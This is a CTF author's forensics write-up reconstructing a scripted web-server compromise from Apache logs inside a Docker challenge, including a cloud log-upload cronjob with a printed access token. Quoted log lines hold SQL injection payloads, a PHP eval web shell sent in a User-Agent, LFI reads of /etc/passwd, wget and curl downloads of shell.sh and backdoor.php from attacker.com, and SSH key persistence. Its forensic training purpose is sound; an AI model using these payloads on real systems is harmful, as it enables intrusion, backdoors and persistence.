# Spooky CTF 2026 -  Writeup

I'm excited to share that I recently served as a challenge author for the **Spooky CTF**, hosted by Securinets TEKUP! I contributed two forensics tasks to the event.

As this was my first time on the "other side" of the scoreboard, the experience was a massive learning curve. While I'm proud of the concepts, I definitely encountered some hurdles and made a few mistakes along the way. I've put together a write-up for both tasks where I not only explain the intended solutions but also break down what went wrong and how I plan to improve the player experience next time.

---

## Challenge 1: Jumpy Logs

### Challenge Overview

The first forensics task provided players with a `.tar` file. Upon decompression, it was evident that the file contained a **Docker image**.

### Challenge Design Issues & Lessons Learned

**The Oversight:** My first mistake was the distribution method. By providing the raw `.tar` archive, I inadvertently invited players to perform "static analysis" by unzipping the layers (blobs) directly. While this is a legitimate way to inspect a container, it wasn't the **intended path**, which was for players to load and run the image to interact with the live environment.

**The "Lucky" Save:** Interestingly, I had manually modified the logs inside the running container during the creation process. Because these changes were part of the writable layer or specific to the runtime state, the players who tried to "grep" the raw blobs manually couldn't find the correct information.

**Future Improvement:** In the future, I will distribute challenges via **Docker Hub** or a private registry. This forces players to `docker pull` and `run` the image, ensuring they experience the environment exactly as intended.

### Solution Walkthrough

#### Step 1: Loading and Running the Docker Image

![](images/Pasted%20image%2020260223220304.png)

First, we need to load the Docker image and run it:

![](images/Pasted%20image%2020260223221202.png)
![](images/Pasted%20image%2020260223221223.png)

As you can see, you fall directly into the Apache2 folder. The interesting artifacts are the logs, so let's start there. The access log contains 200 MB of data, which is quite substantial.

#### Step 2: Initial Log Analysis

![](images/Pasted%20image%2020260223221915.png)

Let's start by inspecting the first few lines:

![](images/Pasted%20image%2020260223221944.png)

If you notice something suspicious, the owner of IP `179.110.235.240` seems to have gained access to the server. Let's examine the end of the file:

![](images/Pasted%20image%2020260223222358.png)

Same pattern. We can confirm that the attacker has gained access and is trying to achieve persistence, which seems odd. Let's start answering the netcat questions - maybe we'll understand the scenario along the way.

#### Step 3: Question Analysis

![](images/Pasted%20image%2020260223223341.png)

Great! We got the first question right.

![](images/Pasted%20image%2020260223223502.png)

Now the question gets a little trickier. I tried the first date we found in the head of the access.log, but it seemed to be wrong.

![](images/Pasted%20image%2020260223223656.png)

The task name is "Jumpy Logs," and the idea behind it is that the logs have been changed or tampered with. Let's try to check the cronjobs:

#### Step 4: Discovering the Log Rotation Mechanism

![](images/Pasted%20image%2020260223224107.png)

It seems there are many cronjobs in `/tmp/fake-scripts/`. Let's check the folder:

![](images/Pasted%20image%2020260223224337.png)

You can easily spot that there's a file bigger than the others: `cloud-rotate.sh`. Let's inspect it:

![](images/Pasted%20image%2020260223224449.png)

So the cronjob is zipping the access.log and sending it to an Azure storage account using:
- URL: `https://spookyctf.blob.core.windows.net/jumpylogs/${ZIP_NAME}?${SAS_TOKEN}`
- SAS Token: `se=2030-01-01T00%3A00%3A00Z&sp=rl&spr=https&sv=2022-11-02&sr=c&sig=RSF4aTNCl5vKGgNiQaBTwuGYheWUYMClorFEIsRa468%3D`

Let's try to see inside the container using the Azure CLI for better formatting:

![](images/Pasted%20image%2020260223230602.png)

Only one zip file to be found. Let's download it and see what's inside:

![](images/Pasted%20image%2020260223231745.png)
![](images/Pasted%20image%2020260223232321.png)

After unzipping the folder, you can see clearly that we have 1 GB of information. This was intentional so players cannot copy the logs to an AI and wait for the answer. You'll see that we can get all the answers by inspecting just the top 100 lines.

#### Step 5: Attack Path Analysis

By inspecting the logs carefully, the attack path starts to reveal itself:

![](images/Pasted%20image%2020260223232958.png)

**Phase 1: SQL Injection Attack (07:25:00 - 07:25:58)**

The attacker began the systematic attack at `09/Jan/2026:07:25:00` by performing SQL injection on `product.php`. The logs show a sophisticated blind SQL injection attack:

```
179.110.235.240 - - [09/Jan/2026:07:25:00 +0000] "GET /product.php?id=1%27%20AND%20SLEEP%285%29-- HTTP/1.1" 200 6791 "-" "curl/7.68.0"
179.110.235.240 - - [09/Jan/2026:07:25:05 +0000] "GET /product.php?id=1%27%20OR%20%271%27%3D%271 HTTP/1.1" 200 3436 "-" "python-requests/2.25.1"
179.110.235.240 - - [09/Jan/2026:07:25:10 +0000] "GET /product.php?id=1%27%20AND%20BENCHMARK%285000000%2CMD5%28%27test%27%29%29-- HTTP/1.1" 200 2775 "-" "curl/7.68.0"
```

The attacker used time-based blind SQL injection to extract the session save path:
- Testing with `SLEEP(5)` functions
- Using `BENCHMARK()` for timing attacks
- Systematically extracting `/srv/www/sessions` path character by character

**Phase 2: Web Shell Injection (07:26:09 - 07:27:10)**

After discovering the session path, the attacker injected a web shell through User-Agent header manipulation:

```
179.110.235.240 - - [09/Jan/2026:07:26:16 +0000] "GET /settings.php HTTP/1.1" 200 3588 "http://legacy-system.net/" "<?php @eval($_GET['e']); ?>"
```

The malicious User-Agent `<?php @eval($_GET['e']); ?>` was logged to session files, creating a backdoor.

**Phase 3: Local File Inclusion & Command Execution (07:27:35 - 07:30:37)**

The attacker then exploited a Local File Inclusion (LFI) vulnerability in `view.php`:

```
179.110.235.240 - - [09/Jan/2026:07:27:35 +0000] "GET /view.php?view=/etc/passwd HTTP/1.1" 404 1668 "http://legacy-system.net/" "Mozilla/5.0 (X11; Linux x86_64; rv:78.0) Gecko/20100101 Firefox/78.0"
179.110.235.240 - - [09/Jan/2026:07:28:08 +0000] "GET /view.php?view=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce HTTP/1.1" 200 4653 "http://legacy-system.net/" "sqlmap/1.4.7"
```

Successfully accessing the poisoned session file, the attacker gained remote code execution:

```
179.110.235.240 - - [09/Jan/2026:07:28:43 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&e=whoami HTTP/1.1" 200 2683 "-" "sqlmap/1.4.7"
179.110.235.240 - - [09/Jan/2026:07:28:46 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&e=id HTTP/1.1" 200 3823 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
```

**Phase 4: System Reconnaissance (07:28:58 - 07:30:37)**

The attacker performed extensive system reconnaissance:

```
179.110.235.240 - - [09/Jan/2026:07:28:58 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&cmd=ls%20-la%20/var/www HTTP/1.1" 200 4254 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
179.110.235.240 - - [09/Jan/2026:07:29:09 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&x=cat%20/etc/passwd HTTP/1.1" 200 2961 "-" "curl/7.68.0"
179.110.235.240 - - [09/Jan/2026:07:30:09 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&c=sudo%20-l HTTP/1.1" 200 3460 "-" "curl/7.68.0"
```

**Phase 5: Malware Download (07:29:39 - 07:29:47)**

The attacker downloaded malicious files:

```
179.110.235.240 - - [09/Jan/2026:07:29:39 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&command=wget%20http%3A//attacker.com/shell.sh%20-O%20/tmp/shell.sh HTTP/1.1" 200 1247 "-" "python-requests/2.25.1"
179.110.235.240 - - [09/Jan/2026:07:29:47 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&x=curl%20http%3A//attacker.com/backdoor.php%20-o%20/tmp/backdoor.php HTTP/1.1" 200 3076 "-" "python-requests/2.25.1"
```

**Phase 6: Lateral Movement Attempts (07:31:14 - 07:32:16)**

The attacker attempted lateral movement via SSH to different systems:

```
179.110.235.240 - - [09/Jan/2026:07:31:14 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&c=ssh%20didy%4010.0.1.20 HTTP/1.1" 500 821 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
179.110.235.240 - - [09/Jan/2026:07:31:40 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&x=ssh%203angour%40172.16.0.10 HTTP/1.1" 200 2752 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
179.110.235.240 - - [09/Jan/2026:07:32:16 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&c=ssh%20weld_daiy%4010.0.1.10 HTTP/1.1" 500 1272 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:78.0) Gecko/20100101 Firefox/78.0"
```

Only the SSH attempt to user **"3angour"** at `172.16.0.10` returned a 200 status code, indicating successful access.

**Phase 7: Privilege Escalation & Persistence (07:33:16 - 07:34:33)**

The attacker performed privilege escalation reconnaissance and established persistence:

```
179.110.235.240 - - [09/Jan/2026:07:33:16 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&x=find%20/%20-perm%20-4000%202%3E/dev/null HTTP/1.1" 200 1005 "-" "curl/7.68.0"
```

**SSH Key Persistence Technique:**
```
179.110.235.240 - - [09/Jan/2026:07:34:10 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&c=mkdir%20-p%20/home/admin/.ssh HTTP/1.1" 200 1010 "-" "sqlmap/1.4.7"
179.110.235.240 - - [09/Jan/2026:07:34:20 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&c=echo%20%27ssh-rsa%20AAAAB3NzaC1yc2E...%27%20%3E%3E%20/home/admin/.ssh/authorized_keys HTTP/1.1" 200 2515 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
179.110.235.240 - - [09/Jan/2026:07:34:23 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&x=chmod%20600%20/home/admin/.ssh/authorized_keys HTTP/1.1" 200 2454 "-" "sqlmap/1.4.7"
179.110.235.240 - - [09/Jan/2026:07:34:33 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&x=ssh%20-i%20/root/.ssh/id_rsa%20root%40localhost%20whoami HTTP/1.1" 200 1460 "-" "sqlmap/1.4.7"
```

#### Attack Timeline Summary

| Time | Phase | Action |
|------|-------|--------|
| 07:25:00 | Initial Access | SQL injection on product.php |
| 07:26:16 | Web Shell | User-Agent poisoning for session injection |
| 07:28:08 | LFI Exploitation | Accessing poisoned session via view.php |
| 07:28:43 | RCE | First command execution (whoami) |
| 07:29:39 | Malware Download | Downloaded shell.sh and backdoor.php |
| 07:31:40 | Lateral Movement | Successful SSH to 3angour@172.16.0.10 |
| 07:34:10 | Persistence | SSH key injection for admin account |

![](images/Pasted%20image%2020260223233656.png)

#### Step 6: Command Execution Analysis

For the fourth question, we can find the command by inspecting the logs. The first command executed after gaining RCE was **"whoami"** - a routine command attackers execute when they gain access to a server to identify their current user context.

From the logs:
```
179.110.235.240 - - [09/Jan/2026:07:28:43 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&e=whoami HTTP/1.1" 200 2683 "-" "sqlmap/1.4.7"
```

![](images/Pasted%20image%2020260223234702.png)

#### Step 7: File Upload Investigation

For the fifth question about how many files the attacker uploaded to the victim machine, we can analyze the download commands in the logs:

From the attack logs, we can see exactly **2 files** were downloaded:

1. **shell.sh** - Downloaded via wget:
```
179.110.235.240 - - [09/Jan/2026:07:29:39 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&command=wget%20http%3A//attacker.com/shell.sh%20-O%20/tmp/shell.sh HTTP/1.1" 200 1247 "-" "python-requests/2.25.1"
```

2. **backdoor.php** - Downloaded via curl:
```
179.110.235.240 - - [09/Jan/2026:07:29:47 +0000] "GET /view.php?page=/srv/www/sessions/sess_de7c63f9b7fdbaa8c9bb7ba8cc3c3bce&x=curl%20http%3A//attacker.com/backdoor.php%20-o%20/tmp/backdoor.php HTTP/1.1" 200 3076 "-" "python-requests/2.25.1"
```

![](images/Pasted%20image%2020260223234620.png)
![](images/Pasted%20image%2020260223235538.png)

#### Step 8: Persistence Technique Identification

The sixth question asks about the persistence technique based on the last commands the attacker made. From our detailed log analysis, we can see the SSH key injection technique:

![](images/Pasted%20image%2020260224000527.png)

**Attack Analysis:**
- **Directory Creation:** The attacker runs `mkdir -p /home/admin/.ssh` to ensure the hidden SSH configuration directory exists.
- **Key Injection:** They use `echo 'ssh-rsa ...' >> /home/admin/.ssh/authorized_keys` to "plant" their cryptographic identity into the list of trusted users.
- **Permission Hardening:** The command `chmod 600` is used to set the strict file permissions required by the SSH daemon; if this file is "world-readable," the SSH server will often ignore it for security reasons.
- **Verification:** The final command `ssh -i /root/.ssh/id_rsa root@localhost whoami` shows the attacker attempting to use an existing private key on the system to escalate privileges or verify their access.

The MITRE technique is **Account Manipulation**.

![](images/Pasted%20image%2020260224000725.png)

#### Step 9: MITRE Sub-technique Identification

The last question asks for the MITRE sub-technique ID. After doing some research on Google, we can see it is **T1098.004** - SSH Authorized Keys.

![](images/Pasted%20image%2020260224000831.png)

And that's how we get the flag!
![](images/Pasted%20image%2020260224003344.png)
### Challenge Reflection & Takeaways

**Key Issues Identified:**

1. **Scripted Logs Problem:** The logs were scripted, and the main issue was inconsistent user agent patterns. The attacker performed the same commands from different user agents (curl, python-requests, sqlmap, various browsers), which created confusion for some players. While trying to create realistic noise in the logs, this inconsistency inadvertently misled participants about the attack attribution.

2. **Attack Flow Realism:** The attack chain itself was realistic and followed a logical progression:
   - SQL injection → Session path discovery
   - User-Agent poisoning → Web shell injection  
   - LFI exploitation → Remote code execution
   - System reconnaissance → Lateral movement
   - Privilege escalation → Persistence establishment

3. **Docker Cronjob Limitation:** A technical oversight was that even among the 3 players who solved this task, none pointed out that the Docker container doesn't actually contain functional cronjobs. You can list and even edit cronjobs, but none of them will run unless you:
   - Mount systemd in privileged mode, or
   - Run the cronjob as a host cronjob with commands executed inside the Docker container

4. **Log Rotation Mechanism:** The Azure storage integration was a creative touch that added realism to the scenario, simulating how attackers might discover backup logs in cloud storage.

**What Worked Well:**
- Multi-stage attack progression was educational
- Combination of different attack techniques (SQLi, LFI, RCE, lateral movement)
- MITRE ATT&CK framework integration for learning objectives
- Large log volume prevented simple AI-assisted solving
- Realistic attack chain that follows common penetration testing methodologies

**Self-Assessment:** My own rating for this task is **5.5/10**. The scenario concept was solid and educational, but execution had room for improvement in terms of realism and consistency.

**Future Improvements:**
- **Consistent Attribution:** Ensure attacker actions use consistent user agents and tools
- **Better Distribution Method:** Use Docker Hub/registry instead of tar files to force intended interaction
- **Realistic Container Environment:** Properly configure cronjobs or use alternative scheduling mechanisms
- **Enhanced Testing:** More thorough testing with multiple solvers before release
- **Clearer Scenario Documentation:** Better documentation of intended vs. unintended solution paths
- **Improved Log Scripting:** More realistic timing patterns and tool usage consistency

**Educational Value:**
Despite the issues, the challenge successfully taught:
- Log analysis techniques and pattern recognition
- Multi-stage attack identification and timeline reconstruction
- MITRE ATT&CK framework application in real scenarios
- Forensic investigation methodology
- Docker container analysis and interaction
- Understanding of common web application vulnerabilities (SQLi, LFI, RCE)
- Lateral movement and persistence technique identification

---

## Overall CTF Author Experience

This experience taught me valuable lessons about challenge design, player psychology, and the importance of thorough testing. Creating challenges is significantly different from solving them, and I have a newfound appreciation for challenge authors who create engaging, fair, and educational tasks.

The feedback from players and the solving statistics provided invaluable insights that will help me create better challenges in future CTFs. The key is balancing realism with solvability while ensuring the educational objectives are met.

**Key Learnings for Future Challenge Creation:**
- Test with multiple independent solvers before release
- Document both intended and alternative solution paths
- Ensure technical accuracy in simulated environments
- Balance challenge difficulty with educational value
- Create realistic but consistent attack scenarios
- Provide clear learning objectives aligned with industry frameworks
